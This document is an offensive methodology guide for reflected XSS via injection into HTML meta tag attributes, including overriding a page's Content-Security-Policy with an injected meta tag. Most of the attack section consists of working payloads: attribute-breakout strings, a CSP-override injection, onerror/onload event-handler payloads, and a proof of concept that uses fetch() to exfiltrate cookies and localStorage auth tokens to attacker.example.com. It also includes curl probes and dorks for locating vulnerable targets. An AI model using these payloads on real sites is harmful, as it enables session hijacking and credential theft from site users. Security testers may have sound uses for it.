# CSP Bypass via Meta Tag Injection in `<head>` Context

## Overview

User input reflected inside `<meta>` tag `content` attr → attribute breakout injects arbitrary HTML. Injection early enough in document → `<meta http-equiv="Content-Security-Policy">` injectable to override/weaken existing CSP. Even w/o full CSP override, attribute breakout from `<meta content="">` allows event-handler-bearing tags (`<img onerror>`, `<svg onload>`).

## Indicators of Vulnerability

- URL params/user data reflected verbatim into `<meta>` `content` attr
- Common: `<meta name="description" content="USER_INPUT">`, `<meta property="og:image" content="USER_INPUT">`
- `"` produces literal `"` in response (not `&quot;`)
- Injection in `<head>` before CSP fully processed

## Exploitation Methodology

1. **ID params reflected in `<meta>`.**

   ```bash
   curl -s "https://target.example.com/page?v=CANARY123" | grep -i 'meta.*CANARY\|CANARY.*meta'
   ```

2. **Confirm attr breakout.**

   ```
   ?v=test"><x
   # If response: <meta content="test"><x" />
   # Breakout confirmed
   ```

3. **Inject CSP override meta tag** (head injection, before existing CSP):

   ```
   ?v="><meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-inline' 'unsafe-eval'"><script>alert(document.cookie)</script><!--
   ```

4. **Fallback event-handler injection:**

   ```
   ?v="><img src=x onerror=alert(document.cookie)><!--
   ?v="><svg onload=alert(document.cookie)><!--
   ```

5. **Upgrade to meaningful payload:**

   ```
   ?v="><img src=x onerror=fetch('https://attacker.example.com/?c='+encodeURIComponent(document.cookie))><!--
   ?v="><img src=x onerror=fetch('https://attacker.example.com/?t='+encodeURIComponent(localStorage.getItem('auth_token')))><!--
   ```

## Example Requests and Responses

```http
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'self'; object-src 'none'

<html>
<head>
  <meta content="static/images/milestones/anniversary/anniversary_1.png" />
```

```http
GET /page?v=anniversary_1+%22%3E%3Cimg+src%3Dx+onerror%3Dalert(document.cookie)%3E HTTP/1.1
```

```http
<meta content="static/images/milestones/anniversary/anniversary_1 "><img src=x onerror=alert(document.cookie)>.png" />
```

## Validation

```bash
# Confirm unencoded double-quote
curl -s "https://target.example.com/page?v=CANARY%22TEST" | grep -i 'CANARY'
# Vulnerable: <meta content="CANARY"TEST" />
# Safe:       <meta content="CANARY&quot;TEST" />
```

**POC:**
```
https://target.example.com/page?v="><img src=x onerror=fetch('https://attacker.example.com/?c='+encodeURIComponent(document.cookie))><!--
```

## Testing Meta Tag Injection Points

- `<meta name="description" content="USER_INPUT">`
- `<meta property="og:..." content="USER_INPUT">` — Open Graph
- `<link rel="..." href="USER_INPUT">` — stylesheet/canonical link injection
- `<meta http-equiv="refresh" content="0;url=...">` — open redirect via meta refresh

## Discovery via Search Engine Dorks

```
site:target.example.com inurl:"v=" OR inurl:"version=" OR inurl:"year="
site:target.example.com inurl:"og=" OR inurl:"image="
```

## Key Takeaways

- Template engines encoding `<body>` content often fail to encode values in `<meta>` attrs.
- Meta CSP override reliability browser- and position-dependent; event-handler payloads more reliably effective.
- Same technique applies to `<link href="">` (CSS injection), `<base href="">` (base tag hijack).
- Realistic severity: P3 reflected XSS; P2 if privileged subdomain (admin panel).
